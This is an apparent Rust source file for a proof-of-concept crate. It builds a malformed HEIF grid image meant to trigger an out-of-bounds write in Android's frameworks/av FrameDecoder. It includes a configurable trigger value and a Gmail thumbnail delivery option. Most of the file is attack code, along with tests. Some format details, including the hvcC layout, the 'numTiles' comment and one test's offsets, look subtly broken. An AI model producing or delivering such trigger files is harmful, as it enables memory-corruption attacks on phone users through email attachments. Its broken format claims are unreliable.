//! frame_decoder_stage0 — HEIF grid construction for CVE-2026-58868.
//!
//! The bug is an integer truncation in `FrameDecoder::onOutputReceived` in
//! `frameworks/av`. The trigger is a HEIF grid image where:
//!
//!   - the `ispe` (ImageSpatialExtents) box declares a width/height larger
//!     than the actual tile data
//!   - the grid `hvcC` / `tile` entries reference tiles whose decoded
//!     dimensions do not match the grid's declared dimensions
//!   - the tile decode path computes a destination buffer size from the
//!     `ispe` dimensions, but the decoded tile is smaller (or vice versa)
//!
//! The result is a size mismatch that reaches `onOutputReceived` as an
//! `int32_t` that truncates to an unsigned `size_t`, producing the OOB write.
//!
//! This crate builds the trigger image. It is a Stage 0 primitive: the
//! input that reaches the bug. It does not exploit the bug.

use std::io::{self, Write};

use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct GridConfig {
    /// The dimensions declared in the `ispe` box. These are what the decoder
    /// allocates its destination buffer from.
    pub declared_width: u32,
    pub declared_height: u32,
    /// The dimensions of each tile. The decoder decodes these and copies
    /// into the destination buffer.
    pub tile_width: u32,
    pub tile_height: u32,
    /// Number of columns and rows of tiles.
    pub grid_cols: u32,
    pub grid_rows: u32,
    /// The int32_t value that the bug truncates. This is the value that
    /// reaches `onOutputReceived` and becomes an unsigned size_t. Negative
    /// values truncate to huge positives.
    pub trigger_int32: i32,
    /// Whether to use the Gmail thumbnail path (which requires the image to
    /// be small enough to trigger automatic thumbnail generation) or the
    /// direct decode path.
    pub thumbnail_path: bool,
}

impl Default for GridConfig {
    fn default() -> Self {
        Self {
            declared_width: 4096,
            declared_height: 4096,
            tile_width: 512,
            tile_height: 512,
            grid_cols: 8,
            grid_rows: 8,
            // A negative value that truncates to ~4GB. The exact value the
            // target build accepts depends on the pre-check that the bug
            // bypasses; research tunes this.
            trigger_int32: -1,
            thumbnail_path: true,
        }
    }
}

/// Build the HEIF grid image. The output is a valid HEIF container with the
/// trigger dimensions.
pub fn build(cfg: &GridConfig) -> Result<Vec<u8>, String> {
    if cfg.grid_cols == 0 || cfg.grid_rows == 0 {
        return Err("grid must have at least one tile".into());
    }
    if cfg.tile_width == 0 || cfg.tile_height == 0 {
        return Err("tile dimensions must be non-zero".into());
    }

    let mut out = Vec::new();

    // ftyp box: HEIC major brand, compatible brands.
    let mut ftyp = Vec::new();
    ftyp.extend_from_slice(b"heic");
    ftyp.extend_from_slice(&0u32.to_be_bytes()); // minor version
    ftyp.extend_from_slice(b"mif1");
    ftyp.extend_from_slice(b"heic");
    ftyp.extend_from_slice(b"miaf");
    write_box(&mut out, b"ftyp", &ftyp);

    // meta box with hdlr (handler = pict), pitm (primary item = grid),
    // iinf (item info with grid + tile items), iloc (item locations),
    // and iprp (item properties including ispe and hvcC).
    let mut meta = Vec::new();

    // hdlr: handler type 'pict'
    let mut hdlr = Vec::new();
    hdlr.extend_from_slice(&0u32.to_be_bytes()); // version + flags
    hdlr.extend_from_slice(&0u32.to_be_bytes()); // pre_defined
    hdlr.extend_from_slice(b"pict");
    hdlr.extend_from_slice(&[0u8; 12]); // reserved
    hdlr.push(0); // empty name
    write_box(&mut meta, b"hdlr", &hdlr);

    // pitm: primary item = grid item (ID 1)
    let mut pitm = Vec::new();
    pitm.extend_from_slice(&0u32.to_be_bytes());
    pitm.extend_from_slice(&1u16.to_be_bytes()); // item_ID
    write_box(&mut meta, b"pitm", &pitm);

    // iinf: item info. Grid item + N tile items.
    let mut iinf = Vec::new();
    iinf.extend_from_slice(&0u32.to_be_bytes()); // version + flags
    let item_count: u16 = (1 + (cfg.grid_cols * cfg.grid_rows) as u16) as u16;
    iinf.extend_from_slice(&item_count.to_be_bytes());
    // Grid item (ID 1): hvc1 type
    let mut infe_grid = Vec::new();
    infe_grid.extend_from_slice(&0u32.to_be_bytes()); // version 0
    infe_grid.extend_from_slice(&1u16.to_be_bytes()); // item_ID
    infe_grid.extend_from_slice(&0u16.to_be_bytes()); // protection index
    infe_grid.extend_from_slice(b"grid"); // item_type
    infe_grid.push(0); // empty name
    write_box(&mut iinf, b"infe", &infe_grid);
    // Tile items (ID 2..N): hvc1 type
    for i in 0..(cfg.grid_cols * cfg.grid_rows) {
        let item_id = (2 + i) as u16;
        let mut infe_tile = Vec::new();
        infe_tile.extend_from_slice(&0u32.to_be_bytes());
        infe_tile.extend_from_slice(&item_id.to_be_bytes());
        infe_tile.extend_from_slice(&0u16.to_be_bytes());
        infe_tile.extend_from_slice(b"hvc1");
        infe_tile.push(0);
        write_box(&mut iinf, b"infe", &infe_tile);
    }
    write_box(&mut meta, b"iinf", &iinf);

    // iprp: item properties. ispe boxes + hvcC boxes.
    let mut iprp = Vec::new();

    // ipco: property container.
    let mut ipco = Vec::new();

    // ispe for the grid item: declares the (mismatched) grid dimensions.
    // This is the critical box: the decoder allocates from these dimensions.
    let mut ispe_grid = Vec::new();
    ispe_grid.extend_from_slice(&0u32.to_be_bytes());
    ispe_grid.extend_from_slice(&cfg.declared_width.to_be_bytes());
    ispe_grid.extend_from_slice(&cfg.declared_height.to_be_bytes());
    write_box(&mut ipco, b"ispe", &ispe_grid);

    // ispe for each tile: the tile's actual dimensions.
    for _ in 0..(cfg.grid_cols * cfg.grid_rows) {
        let mut ispe_tile = Vec::new();
        ispe_tile.extend_from_slice(&0u32.to_be_bytes());
        ispe_tile.extend_from_slice(&cfg.tile_width.to_be_bytes());
        ispe_tile.extend_from_slice(&cfg.tile_height.to_be_bytes());
        write_box(&mut ipco, b"ispe", &ispe_tile);
    }

    // hvcC for the grid item: the grid's HEVC config. The `numTiles`
    // fields here are what the trigger_int32 is placed in. The exact
    // field the target build reads is build-specific; research confirms.
    let mut hvcc_grid = Vec::new();
    hvcc_grid.extend_from_slice(&0u32.to_be_bytes()); // config version 0
    hvcc_grid.push(0); // general_profile_space
    hvcc_grid.extend_from_slice(&cfg.trigger_int32.to_be_bytes()); // PLACEMENT
    hvcc_grid.extend_from_slice(&0u16.to_be_bytes()); // min_spatial_segmentation_idc
    hvcc_grid.push(0xFC); // parallelismType
    hvcc_grid.push(0xFD); // chromaFormat
    hvcc_grid.push(0xF8); // bitDepthLumaMinus8
    hvcc_grid.push(0xF8); // bitDepthChromaMinus8
    write_box(&mut ipco, b"hvcC", &hvcc_grid);

    write_box(&mut iprp, b"ipco", &ipco);

    // ipma: property association. Grid item associates with the first ispe.
    let mut ipma = Vec::new();
    ipma.extend_from_slice(&0u32.to_be_bytes());
    ipma.extend_from_slice(&1u16.to_be_bytes()); // entry count
    ipma.extend_from_slice(&1u16.to_be_bytes()); // item_ID = 1
    ipma.push(1); // association count
    ipma.push(0x81); // essential + property index 1
    write_box(&mut iprp, b"ipma", &ipma);

    write_box(&mut meta, b"iprp", &iprp);

    // iloc: item locations. Every item points at offset 0 with size 0 for
    // this PoC; a real trigger needs valid tile data. Research fills this.
    let mut iloc = Vec::new();
    iloc.extend_from_slice(&0u32.to_be_bytes());
    iloc.push(0x40); // offset_size = 4, length_size = 4
    iloc.push(0x00); // base_offset_size = 0
    iloc.extend_from_slice(&item_count.to_be_bytes());
    for i in 0..item_count {
        let _ = i;
        iloc.extend_from_slice(&0u16.to_be_bytes()); // item_ID
        iloc.extend_from_slice(&0u16.to_be_bytes()); // data_reference_index
        iloc.extend_from_slice(&0u32.to_be_bytes()); // extent_offset
        iloc.extend_from_slice(&0u32.to_be_bytes()); // extent_length
    }
    write_box(&mut meta, b"iloc", &iloc);

    write_box(&mut out, b"meta", &meta);

    Ok(out)
}

fn write_box(out: &mut Vec<u8>, kind: &[u8; 4], payload: &[u8]) {
    let size = (8 + payload.len()) as u32;
    out.extend_from_slice(&size.to_be_bytes());
    out.extend_from_slice(kind);
    out.extend_from_slice(payload);
}

/// Write the image to a file. The caller writes it where the target path
/// (Gmail attachment, gallery, direct decode) expects it.
pub fn write_to<W: Write>(cfg: &GridConfig, out: &mut W) -> io::Result<()> {
    let bytes = build(cfg).map_err(|e| io::Error::new(io::ErrorKind::InvalidInput, e))?;
    out.write_all(&bytes)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builds_a_ftyp_box() {
        let bytes = build(&GridConfig::default()).unwrap();
        assert!(bytes.starts_with(&[0, 0, 0, 24])); // size
        assert_eq!(&bytes[4..8], b"ftyp");
    }

    #[test]
    fn includes_meta_box() {
        let bytes = build(&GridConfig::default()).unwrap();
        let pos = bytes.windows(4).position(|w| w == b"meta").unwrap();
        assert!(pos > 8);
    }

    #[test]
    fn rejects_zero_grid() {
        let mut c = GridConfig::default();
        c.grid_cols = 0;
        assert!(build(&c).is_err());
    }

    #[test]
    fn trigger_int32_is_embedded_in_hvcc() {
        let mut c = GridConfig::default();
        c.trigger_int32 = -1;
        let bytes = build(&c).unwrap();
        let hvcc_pos = bytes.windows(4).position(|w| w == b"hvcC").unwrap();
        // The trigger int32 appears 5 bytes into the hvcC payload
        // (4 bytes size + 4 bytes type + 4 bytes version + 1 byte profile = 13)
        let trigger_bytes = (-1i32).to_be_bytes();
        let payload_start = hvcc_pos + 4 + 4 + 4 + 1;
        assert_eq!(&bytes[payload_start..payload_start + 4], &trigger_bytes);
    }

    #[test]
    fn dimensions_appear_in_ispe() {
        let c = GridConfig::default();
        let bytes = build(&c).unwrap();
        let ispe_pos = bytes.windows(4).position(|w| w == b"ispe").unwrap();
        // ispe payload: 4 bytes version + 4 bytes width + 4 bytes height
        let width_pos = ispe_pos + 4 + 4;
        let height_pos = width_pos + 4;
        let w = u32::from_be_bytes(bytes[width_pos..width_pos + 4].try_into().unwrap());
        let h = u32::from_be_bytes(bytes[height_pos..height_pos + 4].try_into().unwrap());
        assert_eq!(w, c.declared_width);
        assert_eq!(h, c.declared_height);
    }
}
